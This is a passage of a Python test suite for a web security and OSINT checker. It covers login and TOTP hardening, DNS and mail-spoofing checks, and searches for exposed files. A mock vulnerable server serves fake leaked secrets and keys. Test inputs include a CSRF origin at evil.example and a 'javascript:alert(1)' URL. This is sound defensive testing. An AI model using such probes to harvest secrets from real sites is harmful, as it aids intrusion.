            self.assertEqual(r.returncode, 0)
            self.assertIn("https://www.google.com/maps?q=47.498,19.04", r.stdout.decode("utf-8"))
            empty = os.path.join(d, "b.jpg")
            with open(empty, "wb") as f: f.write(b"\xff\xd8\xff\xd9")
            self.assertEqual(run(["--exif", empty]).returncode, 1)
            self.assertEqual(run(["--exif", os.path.join(d, "nincs.jpg")]).returncode, 1)
            t = InteractiveBase(); t.drive = InteractiveBase.drive.__get__(t)
            out, _, _ = t.drive(dork.action_exif, [os.path.join(d, "nincs.jpg"), img, "0"])
            self.assertIn("No such file", out)
            self.assertIn("EOS 80D", out)
        self.assertIn("2023-11-14 22:13:20 UTC", run(["--time", "1700000000"]).stdout.decode("utf-8"))
        self.assertEqual(run(["--time", "abc"]).returncode, 1)
        for f in ("--exif", "--time", "--note", "--webcheck"):
            self.assertEqual(run([f]).returncode, 1)
        t = InteractiveBase(); t.drive = InteractiveBase.drive.__get__(t)
        out, _, _ = t.drive(dork.action_time, ["abc", "1700000000", ""])
        self.assertIn("I don't recognize", out)
        self.assertIn("CET", out)


class TestWebNavigation(unittest.TestCase):
    def test_every_tab_has_a_menu_item_and_back(self):
        page = dork.web_route("/")[2].decode("utf-8")
        sections = re.findall(r'<section id="tab-([a-z]+)"', page)
        buttons = re.findall(r'<button data-tab="([a-z]+)"', page)
        self.assertEqual(sorted(sections), sorted(buttons))
        self.assertEqual(len(buttons), len(set(buttons)))
        self.assertEqual(buttons[0], "home")
        self.assertEqual(len(re.findall(r'<div class="nav-group"', page)), 6)
        self.assertNotIn('<section id="tab-home" hidden', page)                      # home opens first
        for t in sections:
            if t != "home": self.assertIn(f'<section id="tab-{t}" hidden', page)
        for b in re.findall(r'<button data-tab="[a-z]+"[^>]*>', page):
            self.assertIn('data-desc="', b)                                         # every tile has a description
        self.assertNotIn("innerHTML", page)


class _SiteHandler(http.server.BaseHTTPRequestHandler):
    """Test website. mode: vuln (many real flaws), catchall (200 + matching words on every path), good."""
    def log_message(self, *a): pass

    def do_GET(self):
        mode, p = self.server.mode, self.path
        if mode == "vuln":
            files = {"/.git/HEAD": b"ref: refs/heads/main\n", "/.env": b"DB_HOST=localhost\nDB_PASSWORD=hunter2\n",
                     "/.git/config": b"[core]\n\trepositoryformatversion = 0\n",
                     "/.env.production": b"APP_KEY=base64:x\nDB_PASSWORD=prod\n",
                     "/id_rsa": b"-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXk=\n",
                     "/backup.zip": b"PK\x03\x04\x14\x00\x00\x00",
                     "/storage/logs/laravel.log": b"[2024-01-02 03:04:05] production.ERROR: SQLSTATE[HY000]\n",
                     "/phpmyadmin/": b"<html><head><title>phpMyAdmin</title></head><form></form></html>",
                     "/uploads/": b"<html><head><title>Index of /uploads</title></head></html>",
                     "/backup.sql": b"-- MySQL dump 10.13\nCREATE TABLE users (id int);\n",
                     "/.DS_Store": b"\x00\x00\x00\x01Bud1\x00\x00",
                     "/phpinfo.php": b"<html><title>phpinfo()</title>PHP Version 7.4.3</html>",
                     "/swagger.json": b'{"swagger": "2.0", "paths": {"/users": {}}}',
                     "/graphql?query=%7B__schema%7BqueryType%7Bname%7D%7D%7D": b'{"data": {"__schema": {"queryType": {"name": "Query"}}}}',
                     "/admin/": b'<html><form method="post"><input name="u"><input type="password" name="p"></form></html>',
                     "/static/app.js": b'var cfg = {aws: "' + FAKE_AWS_KEY.encode() + b'"};\n//# sourceMappingURL=app.js.map\n',
                     "/static/app.js.map": b'{"version": 3, "sources": ["src/app.ts"], "mappings": "AAAA", '
                                           b'"sourcesContent": ["const stripe = \'sk_' + b'live_' + b'abcdefghijklmnopqrstuvwx\'"]}',  # split: a fake key, not a real one
                     "/favicon.ico": b"\x00\x00\x01\x00\x01\x00\x10\x10" + bytes(range(64))}
            if p in files:
                self.send_response(200); self.end_headers(); self.wfile.write(files[p]); return
            if p == "/":
                self.send_response(200)
                for k, v in (("Content-Type", "text/html"), ("X-Powered-By", "PHP/7.4.3"),
                             ("Set-Cookie", "session=abc; Path=/")):
                    self.send_header(k, v)
                origin = self.headers.get("Origin", "")
                if re.fullmatch(r"https://[A-Za-z0-9.-]{1,100}", origin):      # reflect any (valid) origin
                    self.send_header("Access-Control-Allow-Origin", origin)
                    self.send_header("Access-Control-Allow-Credentials", "true")
                self.end_headers(); self.wfile.write(b'<html><head><title>Index of /</title><meta name="generator" '
                                                     b'content="WordPress 5.8.1"><link href="/wp-content/x.css">'
                                                     b'<link rel="canonical" href="http://elsewhere.example/">'
                                                     b'<script src="https://code.jquery.com/jquery-1.12.4.min.js"></script>'
                                                     b'<script src="/static/app.js"></script>'
                                                     b'</head><body><form action="/login"><input type="password" name="p">'
                                                     b'</form><!-- TODO: the admin password is in config.php -->'
                                                     b'<a href="mailto:dev@vuln.example">x</a> db: 10.1.2.3</body></html>'); return
            self.send_response(404); self.end_headers(); return
        if mode == "robots":
            import gzip
            sm = (b"<urlset><url><loc>%s/about</loc></url><url><loc> %s/admin/panel </loc></url>"
                  b"<url><loc>%s/backup/2023.zip</loc></url></urlset>") % ((self.server.base.encode(),) * 3)
            files = {"/robots.txt": (b"# comment\nUser-agent: *\nUser-agent: Googlebot\nDisallow: /admin/\n"
                                     b"Disallow: /tmp*.php$\nAllow: /public\n\nUser-agent: BadBot\nDisallow: /\n"
                                     b"Sitemap: /sitemap_index.xml\n"),
                     "/sitemap_index.xml": b"<sitemapindex><sitemap><loc>/sm1.xml.gz</loc></sitemap></sitemapindex>",
                     "/sm1.xml.gz": gzip.compress(sm)}
            if p in files:
                self.send_response(200); self.end_headers(); self.wfile.write(files[p]); return
            self.send_response(404); self.end_headers(); return
        if mode == "catchall":
            self.send_response(200); self.send_header("Content-Type", "text/html"); self.end_headers()
            self.wfile.write(b"<!doctype html><title>Shop</title>" + p.encode() +
                             b" ref: refs/heads/main DB_PASSWORD=1 define( <title>phpinfo()</title> PHP Version"); return
        if p == "/start":
            self.send_response(301); self.send_header("Location", "/"); self.end_headers(); return
        self.send_response(200 if p == "/" else 404)
        for k, v in (("Content-Type", "text/html"), ("Content-Security-Policy", "default-src 'self'; frame-ancestors 'none'"),
                     ("X-Content-Type-Options", "nosniff"), ("Referrer-Policy", "no-referrer"),
                     ("Set-Cookie", "s=1; Secure; HttpOnly; SameSite=Lax")):
            self.send_header(k, v)
        self.end_headers(); self.wfile.write(b"<!doctype html><html></html>")

    def version_string(self):
        return {"good": "nginx", "vuln": "nginx/1.18.0"}.get(self.server.mode, "BaseHTTP")


class TestLogin(unittest.TestCase):
    """Login form, sessions, two-factor codes (TOTP), logout -- against a real server."""
    KEY = "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ"          # base32 of "12345678901234567890" (RFC 6238 test key)

    def start(self, password="titok-jelszo", totp=None, **kw):
        import threading
        srv = dork.make_server("127.0.0.1", 0, password=password, quiet=True, totp_secret=totp, **kw)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(lambda: (srv.shutdown(), srv.server_close()))
        return "http://127.0.0.1:%d" % srv.server_address[1]

    def req(self, url, data=None, headers=None):
        import urllib.request, urllib.error

        class NoRedirect(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k): return None
        op = urllib.request.build_opener(NoRedirect)
        body = urllib.parse.urlencode(data).encode() if data is not None else None
        r = urllib.request.Request(url, data=body, headers=headers or {})
        try:
            with op.open(r, timeout=10) as resp:
                return resp.status, resp.headers, resp.read()
        except urllib.error.HTTPError as e:
            return e.code, e.headers, e.read()

    def code(self, offset=0):
        import time
        return dork.totp_code(dork._b32_secret(self.KEY), int(time.time() // 30) + offset)

    def cookie(self, h):
        c = h.get("Set-Cookie", "")
        return c.split(";", 1)[0]

    def test_rfc6238_vectors(self):
        k = b"12345678901234567890"
        for t, exp in ((59, "94287082"), (1111111109, "07081804"), (1234567890, "89005924"), (2000000000, "69279037")):
            self.assertEqual(dork.totp_code(k, t // 30, 8), exp)
        self.assertEqual(dork._b32_secret(self.KEY), k)
        self.assertEqual(dork._b32_secret("gezd gnbv gy3t qojq gezd gnbv gy3t qojq"), k)
        for bad in ("", "abc!", "AAAA", "1111"):
            self.assertIsNone(dork._b32_secret(bad))
        self.assertEqual(dork.totp_match(k, "287 082", now=59), 1)
        self.assertEqual(dork.totp_match(k, "287082", now=89), 1)            # one step of clock drift is fine
        self.assertIsNone(dork.totp_match(k, "287082", now=200))
        self.assertIsNone(dork.totp_match(k, "28708x", now=59))
        self.assertEqual(len(dork._b32_secret(dork.totp_new_secret())), 20)

    def test_password_login_form(self):
        base = self.start()
        st, h, body = self.req(base + "/", headers={"Accept": "text/html"})
        self.assertEqual(st, 401)
        self.assertIn('action="/login"', body.decode())
        self.assertNotIn("WWW-Authenticate", h)                             # form, not the browser popup
        self.assertNotIn('name="code"', body.decode())                      # no second factor configured
        self.assertIn("form-action 'self'", h["Content-Security-Policy"])
        st, h, body = self.req(base + "/login", {"password": "rossz"})
        self.assertEqual(st, 401); self.assertIn("Wrong password", body.decode())
        st, h, _ = self.req(base + "/login", {"password": "titok-jelszo"})
        self.assertEqual((st, h["Location"]), (303, "/"))
        ck = h["Set-Cookie"]
        for flag in ("HttpOnly", "SameSite=Lax", "Path=/", "Max-Age=43200"):
            self.assertIn(flag, ck)
        self.assertNotIn("Secure", ck)                                      # plain HTTP here
        st, _, body = self.req(base + "/", headers={"Cookie": self.cookie(h)})
        self.assertEqual(st, 200)
        self.assertIn('id="logout" href="/logout">', body.decode())         # logout link visible
        self.assertEqual(self.req(base + "/api/meta", headers={"Cookie": self.cookie(h)})[0], 200)
        st, h2, _ = self.req(base + "/logout", headers={"Cookie": self.cookie(h)})
        self.assertEqual(st, 303); self.assertIn("Max-Age=0", h2["Set-Cookie"])
        self.assertEqual(self.req(base + "/api/meta", headers={"Cookie": self.cookie(h)})[0], 401)   # session gone
        self.assertEqual(self.req(base + "/api/meta", headers={"Cookie": "ov_session=kitalalt"})[0], 401)
        import base64                                                       # scripts: Basic auth still works
        basic = {"Authorization": "Basic " + base64.b64encode(b"x:titok-jelszo").decode()}
        st, _, body = self.req(base + "/", headers=basic)
        self.assertEqual(st, 200); self.assertIn('id="logout" href="/logout" hidden', body.decode())

    def test_two_factor(self):
        base = self.start(totp=self.KEY)
        st, h, body = self.req(base + "/", headers={"Accept": "text/html"})
        self.assertIn('name="code"', body.decode())
        st, h, body = self.req(base + "/api/meta")
        self.assertEqual(st, 401); self.assertNotIn("WWW-Authenticate", h)
        import base64                                                       # password alone is never enough
        basic = {"Authorization": "Basic " + base64.b64encode(b"x:titok-jelszo").decode()}
        self.assertEqual(self.req(base + "/api/meta", headers=basic)[0], 401)
        self.assertEqual(self.req(base + "/login", {"password": "titok-jelszo"})[0], 401)
        self.assertEqual(self.req(base + "/login", {"password": "titok-jelszo", "code": "000000" if self.code() != "000000" else "111111"})[0], 401)
        self.assertEqual(self.req(base + "/login", {"password": "rossz", "code": self.code()})[0], 401)
        code = self.code()
        st, h, _ = self.req(base + "/login", {"password": "titok-jelszo", "code": code[:3] + " " + code[3:]})
        self.assertEqual(st, 303)
        self.assertEqual(self.req(base + "/api/meta", headers={"Cookie": self.cookie(h)})[0], 200)
        self.assertEqual(self.req(base + "/login", {"password": "titok-jelszo", "code": code})[0], 401)   # a code works once

    def test_login_guards(self):
        with mock.patch.object(dork, "AUTH_MAX_FAILURES", 3):
            base = self.start()
            for _ in range(3):
                self.assertEqual(self.req(base + "/login", {"password": "x"})[0], 401)
            st, _, body = self.req(base + "/login", {"password": "titok-jelszo"})   # locked out, even if right
            self.assertEqual(st, 429)
        base = self.start()
        st = self.req(base + "/login", {"password": "titok-jelszo"}, headers={"Origin": "https://evil.example"})[0]
        self.assertEqual(st, 403)                                           # login CSRF from another site
        st, h, _ = self.req(base + "/login", {"password": "titok-jelszo"}, headers={"Origin": base})
        self.assertEqual(st, 303)
        self.assertEqual(self.req(base + "/login", {"password": "a" * 5000})[0], 413)
        self.assertEqual(self.req(base + "/" + "a" * 61000)[0], 414)
        self.assertNotEqual(self.req(base + "/api/iocs?text=" + "a" * 20000)[0], 414)    # long pasted text still fine
        self.assertEqual(self.req(base + "/healthz")[0], 200)
        open_base = self.start(password=None)                              # no password: no login at all
        self.assertEqual(self.req(open_base + "/login", {"password": "x"})[0], 405)
        with self.assertRaises(ValueError): dork.make_server("127.0.0.1", 0, password=None, totp_secret=self.KEY)
        with self.assertRaises(ValueError): dork.make_server("127.0.0.1", 0, password="p", totp_secret="nem-base32!")

    def test_secure_cookie_behind_https_proxy(self):
        base = self.start(trust_proxy=True)
        st, h, _ = self.req(base + "/login", {"password": "titok-jelszo"}, headers={"X-Forwarded-Proto": "https"})
        self.assertIn("Secure", h["Set-Cookie"])
        self.assertIn("Strict-Transport-Security", h)


class TestStrongerChecks(unittest.TestCase):
    """DNS (mocked DNS-over-HTTPS), e-mail spoofing protection, RDAP, outdated software, page scan."""

    def doh(self, zone):
        """zone: {(name, type): [data]} ; missing name -> NXDOMAIN."""
        def get(url, timeout=25.0, limit=8000000, cache=True, headers=None, retries=2):
            q = urllib.parse.parse_qs(urllib.parse.urlsplit(url).query)
            name, t = q["name"][0], q["type"][0]
            if "dns.google" not in url: return None, "nem kéne ide jutni"
            data = zone.get((name, t))
            ans = [{"name": name, "type": dork.DNS_TYPES[t], "data": d} for d in (data or [])]
            status = 0 if any(n == name for n, _ in zone) else 3
            return json.dumps({"Status": status, "AD": zone.get("AD", False), "Answer": ans}).encode(), None
        return mock.patch.object(dork, "_http_get", get)

    def test_txt_join(self):
        self.assertEqual(dork._txt('"v=spf1 include:a.com " "-all"'), "v=spf1 include:a.com -all")
        self.assertEqual(dork._txt('v=spf1 -all'), "v=spf1 -all")
        self.assertEqual(dork._txt('"say \\"hi\\""'), 'say "hi"')

    def test_mail_security_verdicts(self):
        cases = [
            ({("x.hu", "MX"): ["10 mx.x.hu."]}, ["No SPF", "No DMARC"], []),
            ({("x.hu", "MX"): ["10 mx.x.hu."], ("x.hu", "TXT"): ['"v=spf1 +all"'], ("_dmarc.x.hu", "TXT"): ['"v=DMARC1; p=none"']},
             ["+all", "only monitors"], []),
            ({("x.hu", "MX"): ["10 mx.x.hu."], ("x.hu", "TXT"): ['"v=spf1 -all"', '"v=spf1 ~all"']}, ["Several SPF"], []),
            ({("x.hu", "MX"): ["10 mx.x.hu."], ("x.hu", "TXT"): ['"v=spf1 include:_spf.google.com ~all"', '"google-site-verification=1"'],
              ("_dmarc.x.hu", "TXT"): ['"v=DMARC1; p=reject; rua=mailto:d@x.hu"']}, [], ["SPF OK", "DMARC OK (p=reject"]),
            ({("x.hu", "TXT"): ['"v=spf1 ?all"'], ("_dmarc.x.hu", "TXT"): ['"v=DMARC1; rua=mailto:a@x.hu"']}, ["?all", "Invalid DMARC"], []),
            ({("x.hu", "A"): ["1.2.3.4"]}, ["takes no mail"], []),
        ]
        for zone, bad, good in cases:
            with self.doh(zone):
                r = dork.mail_security("x.hu")
            titles = " ".join(f["title"] for f in r["findings"])
            for b in bad: self.assertIn(b, titles, zone)
            for g in good: self.assertTrue(any(g in p for p in r["passed"]), (g, r["passed"]))
            if not bad: self.assertEqual(r["findings"], [], zone)
            for f in r["findings"]: self.assertTrue(f["evidence"] and f["fix"])
        with self.doh({("x.hu", "MX"): ["10 mx.x.hu."], "AD": True}):
            self.assertTrue(any("DNSSEC" in p for p in dork.mail_security("x.hu")["passed"]))
        # subdomain without its own DMARC: the organisational domain's record applies
        with self.doh({("mail.x.co.uk", "MX"): ["5 mx."], ("mail.x.co.uk", "TXT"): ['"v=spf1 -all"'],
                       ("_dmarc.x.co.uk", "TXT"): ['"v=DMARC1; p=quarantine"']}):
            r = dork.mail_security("mail.x.co.uk")
        self.assertEqual(r["findings"], []); self.assertEqual(r["dmarc_at"], "_dmarc.x.co.uk")
        with self.doh({("x.hu", "MX"): ["10 mx.x.hu."], ("selector1._domainkey.x.hu", "TXT"): ['"v=DKIM1; k=rsa; p=MIIB"']}):
            r = dork.mail_security("x.hu", dkim=True)
        self.assertEqual([d["selector"] for d in r["dkim"]], ["selector1"])
        with mock.patch.object(dork, "_http_get", lambda *a, **k: (None, "offline")):
            self.assertEqual(dork.mail_security("x.hu"), {"error": "offline"})

    def test_dns_records_and_fallback(self):
        zone = {("x.hu", "A"): ["1.2.3.4"], ("x.hu", "MX"): ["10 mx.x.hu."], ("x.hu", "CAA"): ['0 issue "letsencrypt.org"'], "AD": True}
        with self.doh(zone):
            r = dork.dns_records("x.hu")
        self.assertEqual(r["records"]["A"], ["1.2.3.4"]); self.assertTrue(r["dnssec"]); self.assertTrue(r["exists"])
        with self.doh({}):
            self.assertFalse(dork.dns_records("nincs.hu")["exists"])
        calls = []

        def flaky(url, **k):                       # first resolver down -> second one answers
            calls.append(url)
            if "dns.google" in url: return None, "le"
            return json.dumps({"Status": 0, "Answer": [{"type": 1, "data": "5.6.7.8"}]}).encode(), None
        with mock.patch.object(dork, "_http_get", flaky):
            self.assertEqual(dork.dns_query("x.hu", "A")["answers"], ["5.6.7.8"])
        self.assertIn("cloudflare-dns.com", calls[-1])
        with mock.patch.object(dork, "_http_get", lambda *a, **k: (b'{"Status": 2}', None)):
            self.assertIn("error", dork.dns_query("x.hu", "A"))

    def test_rdap(self):
        import datetime
        today = datetime.date.today()
        doc = {"ldhName": "EXAMPLE.COM", "handle": "2336799_DOMAIN_COM-VRSN", "status": ["client transfer prohibited"],
               "events": [{"eventAction": "registration", "eventDate": (today - datetime.timedelta(days=10)).isoformat() + "T00:00:00Z"},
                          {"eventAction": "expiration", "eventDate": (today + datetime.timedelta(days=5)).isoformat() + "T00:00:00Z"}],
               "entities": [{"roles": ["registrar"], "vcardArray": ["vcard", [["version", {}, "text", "4.0"], ["fn", {}, "text", "Reg Kft."]]],
                             "entities": [{"roles": ["abuse"], "vcardArray": ["vcard", [["email", {}, "text", "abuse@reg.hu"]]]}]}],
               "nameservers": [{"ldhName": "A.IANA-SERVERS.NET"}, {"ldhName": "B.IANA-SERVERS.NET"}]}
        urls = []
        with mock.patch.object(dork, "_http_get", lambda u, **k: (urls.append(u) or (json.dumps(doc).encode(), None))):
            r = dork.rdap_lookup("https://Example.com/x")
        self.assertEqual(urls[0], "https://rdap.org/domain/example.com")
        self.assertEqual((r["registrar"], r["abuse"], r["age_days"], r["expires_in"]), ("Reg Kft.", "abuse@reg.hu", 10, 5))
        self.assertEqual(r["nameservers"], ["a.iana-servers.net", "b.iana-servers.net"])
        notes = " ".join(t for _, t in r["notes"])
        self.assertIn("Very new domain", notes); self.assertIn("Expires in", notes)
        ipdoc = {"handle": "NET-8-8-8-0-1", "name": "GOGL", "country": "US", "startAddress": "8.8.8.0", "endAddress": "8.8.8.255",
                 "cidr0_cidrs": [{"v4prefix": "8.8.8.0", "length": 24}]}
        with mock.patch.object(dork, "_http_get", lambda u, **k: (urls.append(u) or (json.dumps(ipdoc).encode(), None))):
            r = dork.rdap_lookup("8.8.8.8")
        self.assertEqual(urls[-1], "https://rdap.org/ip/8.8.8.8")
        self.assertEqual((r["kind"], r["cidrs"], r["country"]), ("ip", ["8.8.8.0/24"], "US"))
        with mock.patch.object(dork, "_http_get", lambda *a, **k: (None, "A szolgáltatás hibát adott (HTTP 404). x")):
            r = dork.rdap_lookup("example.hu")
        self.assertIn("RDAP", r["error"]); self.assertIn("who.is", r["links"])
        self.assertIn("error", dork.rdap_lookup("nem domain"))
        for junk in (b"[]", b"nem json", b'{"events": "x", "entities": [5, {"vcardArray": 3}], "nameservers": [1]}'):
            with mock.patch.object(dork, "_http_get", lambda *a, **k: (junk, None)):
                dork.rdap_lookup("example.com")           # never raises

    def test_outdated_software(self):
        h = FakeHeaders({"X-Powered-By": "PHP/8.1.2"})
        body = (b'<script src="/js/jquery-3.4.1.min.js"></script><link href="https://cdn.jsdelivr.net/npm/bootstrap@4.1.3/dist/css/b.css">'
                b'<script src="https://ajax.googleapis.com/ajax/libs/angularjs/1.8.2/angular.min.js"></script>')
        titles = [t for _, t, _, _ in dork.outdated_software(h, body, today="2026-12-09")]
        self.assertTrue(any("PHP 8.1" in t for t in titles))
        self.assertTrue(any("jQuery 3.4.1" in t for t in titles))
        self.assertTrue(any("Bootstrap 4.1.3" in t for t in titles))
        self.assertTrue(any("AngularJS 1.8.2" in t for t in titles))
        ok_body = b'<script src="/jquery-3.7.1.min.js"></script><script src="https://x/bootstrap@5.3.0/b.js"></script>'
        self.assertEqual(dork.outdated_software(FakeHeaders({"X-Powered-By": "PHP/8.3.1"}), ok_body, today="2026-12-09"), [])
        self.assertEqual(dork.outdated_software(FakeHeaders({"X-Powered-By": "PHP/8.1.2"}), b"", today="2025-06-01"), [])

    def test_page_scan(self):
        r = dork._page_scan('<link rel="canonical" href="http://a/"><link rel="alternate" href="http://b/">'
                            '<img src="http://c/x.png"><script src="https://cdn.x/a.js"></script>'
                            '<script src="https://static.site.hu/b.js"></script><script src="/c.js"></script>'
                            '<script src="https://cdn.y/d.js" integrity="sha384-x"></script>', "site.hu")
        self.assertEqual(r["mixed"], ("img", "http://c/x.png"))
        self.assertEqual(r["no_sri"], ["https://cdn.x/a.js"])         # own subdomain and SRI-protected excluded
        self.assertFalse(r["password"])
        self.assertIsNone(dork._page_scan('<link rel="canonical" href="http://a/">')["mixed"])
        self.assertEqual(dork._page_scan("<form action='http://x/p'><input TYPE=Password>")["http_form"], "http://x/p")
        dork._page_scan("<" * 100000 + "<script src=")                # hostile page: no exception, linear

    def test_webcheck_includes_mail_security(self):
        base = TestWebCheck.site("good")
        port = base.rsplit(":", 1)[1]
        fake_mail = {"findings": [{"level": "medium", "title": "No DMARC record: x", "evidence": "TXT", "fix": "f", "url": "https://dns.google/query?name=bolt.test"}],
                     "passed": ["SPF OK (-all): v=spf1 -all"], "unknown": []}
        with mock.patch.object(dork, "_wc_check_host", lambda h: (["127.0.0.1"], None)), \
                mock.patch.object(dork, "mail_security", lambda d: dict(fake_mail, domain=d)) as ms, \
                mock.patch.object(dork.urllib.request, "getproxies", lambda: {}):
            r = dork.web_check(f"http://www.bolt.test:{port}/")
        self.assertIn("No DMARC record: x", [f["title"] for f in r["findings"]])
        self.assertIn("SPF OK (-all): v=spf1 -all", r["passed"])

    def test_routes_and_cli(self):
        with mock.patch.object(dork, "dns_records", lambda d: {"domain": d, "records": {}, "dnssec": False, "exists": True, "errors": []}):
            st, _, b, _ = dork.web_route("/api/dns?q=Example.com")
        self.assertEqual((st, json.loads(b)["domain"]), (200, "example.com"))
        self.assertEqual(dork.web_route("/api/mailsec?q=")[0], 400)
        self.assertEqual(dork.web_route("/api/mailsec?q=nem domain")[0], 400)
        with mock.patch.object(dork, "rdap_lookup", lambda q: {"error": "nincs", "links": {"who.is": "https://who.is/whois/x.hu"}}):
            st, _, b, _ = dork.web_route("/api/whois?q=x.hu")
        self.assertEqual(st, 404); self.assertIn("links", json.loads(b))
        with mock.patch.object(dork, "rdap_lookup", lambda q: {"kind": "ip", "query": q, "notes": [("warn", "x")], "events": {},
                                                               "status": [], "nameservers": []}):
            st, _, b, _ = dork.web_route("/api/whois?q=8.8.8.8")
        self.assertEqual(json.loads(b)["notes"], [{"kind": "warn", "text": "x"}])
        page = dork.web_route("/")[2].decode()
        for tab in ("whois", "dns", "mailsec"):
            self.assertIn(f'data-tab="{tab}"', page); self.assertIn(f'id="tab-{tab}"', page)

        def run(*argv):
            buf = io.StringIO()
            with mock.patch.object(sys, "argv", ["dork.py", *argv]), redirect_stdout(buf):
                rc = dork.cli_main()
            dork.CLI_MODE = False
            return rc, buf.getvalue()
        with self.doh({("x.hu", "MX"): ["10 mx.x.hu."], ("x.hu", "TXT"): ['"v=spf1 +all"']}):
            rc, out = run("--mailsec", "x.hu")
        self.assertEqual(rc, 2); self.assertIn("+all", out)                # exit code 2: serious problem
        with self.doh({("x.hu", "A"): ["1.2.3.4"]}):
            rc, out = run("--dns", "x.hu")
        self.assertEqual(rc, 0); self.assertIn("1.2.3.4", out)
        with mock.patch.object(dork, "_http_get", lambda *a, **k: (None, "offline")):
            self.assertEqual(run("--whois", "example.com")[0], 1)
            self.assertEqual(run("--dns", "x.hu")[0], 1)
        self.assertEqual(run("--dns")[0], 1)


class FakeHeaders(dict):
    def get_all(self, k):
        v = self.get(k)
        return v if isinstance(v, list) else ([v] if v else None)


class TestNewSources(unittest.TestCase):
    """Subdomains, archive, robots/sitemap, tech fingerprint, self-update, version polling."""

    def fake_get(self, responses):
        calls = []

        def get(url, timeout=25.0, limit=8000000, cache=True, **k):
            calls.append(url)
            for key, val in responses:
                if key in url: return val
            return None, "nincs hálózat"
        return calls, get

    def test_subdomains_from_ct_logs(self):
        rows = [{"name_value": "www.example.com\n*.dev.example.com", "not_before": "2020-01-01T00:00:00", "not_after": "2099-01-01T00:00:00"},
                {"name_value": "admin.example.com", "not_before": "2019-05-01", "not_after": "2020-05-01"},
                {"name_value": "evil.com\nexample.com.evil.com\nbad name.example.com", "not_before": "", "not_after": ""},
                {"name_value": "WWW.EXAMPLE.COM.", "not_before": "2018-01-01", "not_after": "2019-01-01"}, "junk", {"name_value": 5}]
        calls, get = self.fake_get([("crt.sh", (json.dumps(rows).encode(), None))])
        with mock.patch.object(dork, "_http_get", get):
            r = dork.subdomains("example.com")
        names = [d["name"] for d in r["subdomains"]]
        self.assertEqual(names, ["admin.example.com", "dev.example.com", "www.example.com"])
        www = r["subdomains"][2]
        self.assertEqual((www["certs"], www["first"], www["last"], www["active"]), (2, "2018-01-01", "2099-01-01", True))
        self.assertTrue(r["subdomains"][1]["wildcard"])
        self.assertEqual(r["subdomains"][0]["interesting"], "admin")
        self.assertFalse(r["subdomains"][0]["active"])
        self.assertIn("q=%25.example.com", calls[0])
        for bad in ((b"<html>502</html>", None), (b'{"a":1}', None), (None, "A szolgáltatás nem érhető el: x")):
            with mock.patch.object(dork, "_http_get", lambda *a, **k: bad):
                self.assertIn("error", dork.subdomains("example.com"))

    def test_wayback(self):
        first = [["timestamp", "original", "statuscode"], ["19990101000000", "http://example.com/", "200"]]
        last = [["timestamp", "original", "statuscode"], ["20260101000000", "https://example.com/", "200"]]
        years = first + [["20100505000000", "http://example.com/", "200"]]
        risky = [["timestamp", "original", "mimetype"], ["20150101000000", "http://example.com/old/backup.sql", "text/plain"], ["bad"],
                 ["20160101000000", "https://dev.example.com/.env", "text/plain"],
                 ["20160101000000", "https://www.example.com/.git/config", "text/html"],          # an error page saved at that address
                 ["20160101000000", "https://evil.org/x.sql", "text/plain"]]                      # not the domain: dropped
        docs = [["timestamp", "original", "mimetype"], ["20150101000000", "http://example.com/old/backup.sql", "text/plain"],
                ["20170101000000", "https://example.com/files/Price-List.XLSX", "application/vnd.ms-excel"],
                ["20170101000000", "https://example.com/about.pdf", "application/pdf"]]
        params = [["timestamp", "original"],
                  ["20180101000000", "https://app.example.com/login?next=/home&token=a8F3kq9ZpL2mXv7RtY4w"],
                  ["20180102000000", "https://app.example.com/login?token=zzzzzzzzzzzzzzzzzzzz&next=/x"],
                  ["20180102000000", "https://www.example.com/?uuid=wp_7_1213382&sid=wp_7_1213382"],
                  ["20180103000000", "https://www.example.com/search?q=a"], ["20180104000000", "https://www.example.com/search?q=b"],
                  ["20180105000000", 'https://www.example.com/%22%20rel=%22x?s=1'], ["20180106000000", "https://evil.org/?a=1"],
                  ["20180107000000", "https://www.example.com/dl?file=report.pdf&id=7"], ["20180108000000", "https://www.example.com/p?=x&%%%=1"]]
        scans = {"results": [{"_id": "0b1c2d3e-0000-4000-8000-000000000001", "task": {"time": "2024-05-05T10:00:00Z", "url": "https://example.com/"},
                              "page": {"domain": "www.example.com", "url": "https://www.example.com/", "title": "Example", "status": 200, "ip": "93.184.216.34"}},
                             {"_id": "bad", "task": {"time": "2023-01-01T00:00:00Z"}, "page": {"domain": "other.org", "url": "https://other.org/"}},
                             {"_id": "x", "task": {"time": "2022-01-01T00:00:00Z"}, "page": {"domain": "example.com", "url": "javascript:alert(1)"}}]}
        calls, get = self.fake_get([("&limit=1", (json.dumps(first).encode(), None)), ("limit=-1", (json.dumps(last).encode(), None)),
                                    ("collapse=timestamp", (json.dumps(years).encode(), None)), ("ppk", (json.dumps(risky).encode(), None)),
                                    ("pdf%7Cdocx", (json.dumps(docs).encode(), None)), ("fl=timestamp%2Coriginal&", (b"", None)),
                                    ("fl=timestamp,original&", (json.dumps(params).encode(), None)), ("urlscan.io", (json.dumps(scans).encode(), None))])
        with mock.patch.object(dork, "_http_get", get):
            r = dork.wayback("example.com")
        self.assertEqual(r["first"], {"date": "1999-01-01", "url": "https://web.archive.org/web/19990101000000/http://example.com/"})
        self.assertEqual(r["last"]["date"], "2026-01-01")
        self.assertEqual([y["year"] for y in r["years"]], ["1999", "2010"])
        self.assertEqual([(f["name"], f["kind"], f["html"]) for f in r["files"]],         # merged, once each; risky first, error pages last
                         [("https://dev.example.com/.env", "password or secret", False), ("http://example.com/old/backup.sql", "database", False),
                          ("https://example.com/files/Price-List.XLSX", "spreadsheet", False), ("https://example.com/about.pdf", "document", False),
                          ("https://www.example.com/.git/config", "source control", True)])
        self.assertEqual(r["files"][0]["host"], "dev.example.com")
        self.assertFalse(r["files_partial"])
        self.assertEqual(r["unknown"], [])
        pages = {(p["host"], p["path"]): p for p in r["params"]}
        self.assertEqual(sorted(pages), [("app.example.com", "/login"), ("www.example.com", "/"), ("www.example.com", "/dl"),
                                         ("www.example.com", "/search")])
        self.assertEqual(pages[("app.example.com", "/login")]["params"], ["next", "token"])
        self.assertEqual(pages[("app.example.com", "/login")]["kinds"], ["redirect", "secret"])
        self.assertEqual(pages[("app.example.com", "/login")]["count"], 2)
        self.assertEqual(pages[("www.example.com", "/dl")]["kinds"], ["file"])
